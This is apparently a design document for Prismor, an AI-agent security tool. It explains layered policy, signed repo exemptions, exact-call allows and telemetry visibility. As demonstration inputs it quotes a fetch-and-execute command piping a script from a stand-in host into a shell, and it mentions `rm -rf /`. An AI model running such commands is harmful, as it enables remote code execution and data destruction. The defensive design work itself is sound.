# Layered Policy & Admin-Granted Exemptions

*How Prismor policy applies at global / project / repo levels, and how a
developer gets an exemption for a specific repo without being able to silently
bypass security — with full telemetry visibility. Companion to the
scoped-agent design ([docs/scoped-agent.md](scoped-agent.md)) and
[docs/live-telemetry.md](live-telemetry.md).*

---

## The problem

A developer working on a **company repo** sometimes legitimately needs a rule
relaxed for *that one repo* (a deploy script that uses `curl | sh`, a sandbox
where a strict rule gets in the way). But:

- They must **not** be able to turn it off themselves — that's a silent bypass.
- The org must still **see** it — a relaxed repo can't become a blind spot.

So: the developer **requests**, the admin **grants**, the relaxation is scoped +
signed + time-boxed, and **telemetry shows it**.

## Policy layers (precedence; the floor always wins)

```
  floor  ── destructive cmd · secret exfil · RCE · priv-esc · DoS  (on in every layer)
   │
  org    ── global policy, applies to all managed repos
   │
  project ─ applies to a Project's repos (e.g. "Client A")        ← expanded to repo patterns server-side
   │
  repo   ── a repo-scoped exemption: relaxes specific NON-floor rules for one repo
```

These layers decide which rules *may* block. Whether a block is carried out also
depends on the install: hooks installed with `--mode observe` on a machine that
is not enrolled report every finding, floor and self-protection included, and
block none. See the table in
[Observe / Enforce](../README.md#observe--enforce-per-rule-policy-authoritative).

Most-specific wins for non-floor rules. The floor (`_NON_OVERRIDABLE_RULE_IDS` +
core block categories) survives every layer — an exemption literally cannot let
`rm -rf /` or secret exfil through.

**One deliberate exception:** an *unmanaged* workspace whose policy was written
by `prismor setup` in enforce mode carries `settings.selection: explicit` — the
user chose their blocking set rule-by-rule, so an unselected floor rule reports
instead of blocking there. The floor's *definitions* still cannot be weakened
(disable/patterns/action edits are ignored), the setting is stripped if it
arrives via a signed org bundle, and enrolled/org-managed devices always keep
the full blocking floor. Prismor's **self-protection rules**
(`agent-config-tampering`, `agent-config-tampering-path`, `prismor-self-edit`,
`audit-trail-tampering`, `memory-integrity-mismatch`, `prismor-package-tampering`,
`prismor-package-tampering-shell`) are never selectable, and no policy, mode or
allowlist can turn them off — they are what keeps the selection itself honest. The only
sanctioned relaxation is the human-opened, password-gated
[`prismor unlock` window](cli-reference.md#making-exceptions), during which an
agent may edit policy (fully logged) but still cannot touch the self-protection
rules or the unlock credential. Org admins can disable or cap that window per
device from the console; the setting rides the signed bundle.

Shared [policy packs](policy-packs.md) sit between the built-in defaults and
the local layers. They can only add rules or tighten them.

Overrides preserve each floor rule's category, so rules protected by a core
category keep their protection against narrowing conditions and later overrides.
Non-floor rules can still change category.

## Seeing which layer won

Four layers merge into one rule table, so the useful question is not "what does
the policy say" but "what governs *this* call, and who decided that". Ask the
rule itself:

```bash
prismor check 'curl https://example.com/x.sh | sh' --explain
```

```
[HIGH] Blocks curl | bash, wget | sh fetch-and-execute chains  (BLOCK)
  rule: remote-execution  evidence: curl https://example.com/x.sh | sh
  category: remote_execution  action: block
  defined by: default policy layer
  mode: enforce — safety floor: core block category 'remote_execution'  →  blocks
```

Two lines carry the answer:

- **`defined by:`** the layer that last wrote this rule — `default`, `project`,
  `remote` (the signed org overlay) or `exemption`. That is where to go to
  change it.
- **`mode:`** whether it blocks or only reports, **and which lever decided**.

That second line matters because `action` is what a rule *asks for* and `mode`
is what it *gets*. A rule can carry `action: block` and still only warn:

```
[HIGH] House rule                                (WARN)
  rule: house-style-guard  action: block
  defined by: project policy layer
  mode: observe — policy default_mode: observe  →  reports only
```

The levers, in the order they are consulted:

| Reason shown | What set it |
|---|---|
| `self-protection rule — always enforces` | Prismor's own wiring; only an unlock window lifts it |
| `safety floor: core block category '…'` | the non-weakenable floor (see above) |
| `device mode override` | the console's per-device observe/enforce switch |
| `rule sets mode: …` | `mode:` on the rule — the authoritative per-rule lever |
| `policy default_mode: …` | nothing more specific applied |

A finding matched inside inert text (a commit message, a PR body, a grep
pattern) is also called out: it describes an action rather than performing one,
so it reports and never blocks.

A leading `prismor check '…'` or `prismor semantic-check '…'` keeps that treatment
when a separate command follows `;`, `&&`, `||` or a newline. This does not
apply to pipes, redirects, substitutions, grouping or heredocs: those retain
the conservative check across the whole command. Later executable matches
still block independently.

### When an exception swallowed it

An allowlist that matches makes a finding vanish, and a vanished finding is
indistinguishable from a rule that never fired — which is how an allowlist that
is too broad survives review. `--explain` shows those too:

```
$ prismor check 'echo zzmarker'
PASS  echo zzmarker

$ prismor check 'echo zzmarker' --explain
[HIGH] House rule                                          (SUPPRESSED)
  suppressed by allowlist 'allow-zz-known' — reviewed by security 2026-09-01
  rule: zz-guard  action: block
  defined by: project policy layer
  mode: enforce — rule sets mode: enforce  →  blocks
```

The rule matched and *would* have blocked; a named exception cancelled it. Only
`--explain` asks for these — the enforcement path never sees a suppressed
finding, so its behaviour is unchanged.

A `type: veto` entry disqualifies every allowlist for a match, so a vetoed
finding is reported as a real one rather than as suppressed.

### One more gate: pre-action events

Blocking also requires the event to be a **pre-action** one (`PreToolUse`,
`UserPromptSubmit`, a `Pre…` surface event). A finding raised on a post-action
event reports but cannot block, whatever its mode — there is nothing left to
stop. This is a property of *when the event arrives*, not of the rule: the same
event type can arrive pre-action on one surface and post-action on another.

## The request → grant flow

1. **Dev requests** (in the repo): `prismor exempt request --reason "deploy.sh uses curl|sh"`.
   Posts `{device key, repo remote, reason}` → a **pending** `PolicyExemption`.
   The dev can only *ask* — they cannot relax anything locally.
2. **Admin reviews** in the console (Admin → Policies → Exemptions, `/admin/policies?section=exemptions`): edits the
   exact relaxation overlay, sets an expiry, approves → status `granted`.
3. The granted exemption is **served in the signed policy bundle**; the device
   verifies the signature and applies it (through the floor-enforcing merge).
4. Request + grant + expiry are written to the **audit log**.

`prismor doctor` pulls the policy on demand and lists each exemption as
requested, applied or expired, with its expiry. While an agent works, the device
pulls the policy at most every 30 seconds.

### A floor-rule block: the exact-call allow

A repo exemption never lifts a floor rule. On an org-managed workspace, the only
way to clear one floor block (short of the user running the command themselves)
is an admin's **exact-call allow**: a rule exemption pinned to that one command.

1. The agent reports the blocked event: `prismor report-fp <event-id> --reason "<why>"`.
   The id and the console link are in the block message.
2. On the console, the admin opens that event and picks **Allow → This exact call**
   (any scope: session, agent, device or org). That writes a `rule_exemptions`
   entry whose `pattern` is the call.
3. Within 30 seconds the device has it. The agent retries **the same call
   unchanged**: the pattern matches only that command, whitespace aside. A
   reworded retry blocks again, and the block message says an exemption exists
   but did not cover the call.

A pattern may also be `sha256:<hex>`, the SHA-256 of the whitespace-normalised
call. Every telemetry record carries it as `call_hash`, also in redacted
capture, so a console can pin a call it has no text for.

## How it is reinforced (the trust model)

| Guarantee | Mechanism |
|---|---|
| Dev can't forge a relaxation | Exemptions are server-authored + **Ed25519-signed**; the runtime applies only signed exemptions (`settings.repo_exemptions` in a local policy file is ignored), and the managed-repo gate ignores local relaxation of a company repo. |
| Relaxation can never weaken core | The exemption overlay goes through the **same `_apply_override`** that enforces `_NON_OVERRIDABLE_RULE_IDS` + the core block-category clamp. Proven in `tests/test_exemptions.py::test_exemption_cannot_disable_core_floor`. |
| Relaxations don't linger | Exemptions are **time-boxed**; after `expires` the repo snaps back to full org policy. The device and server both drop expired ones. |
| **An exempted repo stays visible** | Every telemetry event from the repo is **tagged** `policy_scope = repo_exemption:<id>` + `repo = host/owner/repo`. The dashboard shows which repos run relaxed, by whom, until when — and a "N repos under exemption" surface so they're never forgotten. |
| No silent gap | A company repo is always one of: full org policy · managed-with-visible-exemption · personal (not company data). Never "company repo, unguarded, invisible." |

## What's built (runtime — tested, no control plane needed)

`prismor`:
- `policy_engine._match_exemption` — for a managed workspace, finds the granted,
  non-expired exemption matching the repo from the signed bundle's
  `settings.repo_exemptions`, and applies its `overlay` via `_apply_override`
  (floor-enforcing). Records `engine.active_exemption`.
- `hook_dispatch.py` — tags telemetry `extra` with `policy_scope` (`org` vs
  `repo_exemption:<id>`) + `repo`.
- `telemetry.build_record` — carries `repo` + `policy_scope` on every record (not
  sensitive: only managed/company repos report, so the repo id is org context).
- `PolicyEngine.decision_layer` — which layer decided a rule finding's
  observe/enforce (the layer that set the rule's `mode`, or `default_mode`, or
  the built-in floor / device override). Shipped as `policy_layer` on every
  rule finding, redacted mode included.
- Tests: `tests/test_exemptions.py` (5) + `tests/test_workspace_scope.py` (9) —
  relax-non-core, floor-survives, non-match, expired, telemetry-tag. 499 total green.

## Control plane (to wire when the dev DB is back)

Schema (`prismor-web/prisma`):
- `PolicyExemption { orgId, repoPattern, reason, overlayYaml, status(requested|granted|revoked), requestedByDeviceId, requestedByUserId, grantedBy, expiresAt }`.
- `TelemetryEvent.repo`, `TelemetryEvent.policyScope` (so the dashboard can show
  exempted repos + per-repo activity).

Endpoints:
- `POST /api/devices/exemptions` (device-key auth) — dev requests for its repo.
- `GET/POST /api/admin/exemptions` (ADMIN+) — list pending, grant/edit/revoke,
  with audit. Granting writes the overlay + expiry.
- `/api/policy/resolve` — include granted, non-expired exemptions in
  `settings.repo_exemptions`; `/api/policy/version` — include an exemptions
  signature so changes propagate (mirrors `managedReposSig`).
- `/api/telemetry/ingest` — store `repo` + `policyScope`.

UI:
- Admin → Policies → **Exemptions**: pending requests + active exemptions (repo,
  what's relaxed, requester, expiry, revoke).
- Activity: a "repos under exemption" surface + per-event repo/scope tags.

Project-level policy is expressed by **expanding a Project's repos into repo
patterns server-side**, so the runtime only ever deals with repo patterns +
exemptions — keeping the device simple.
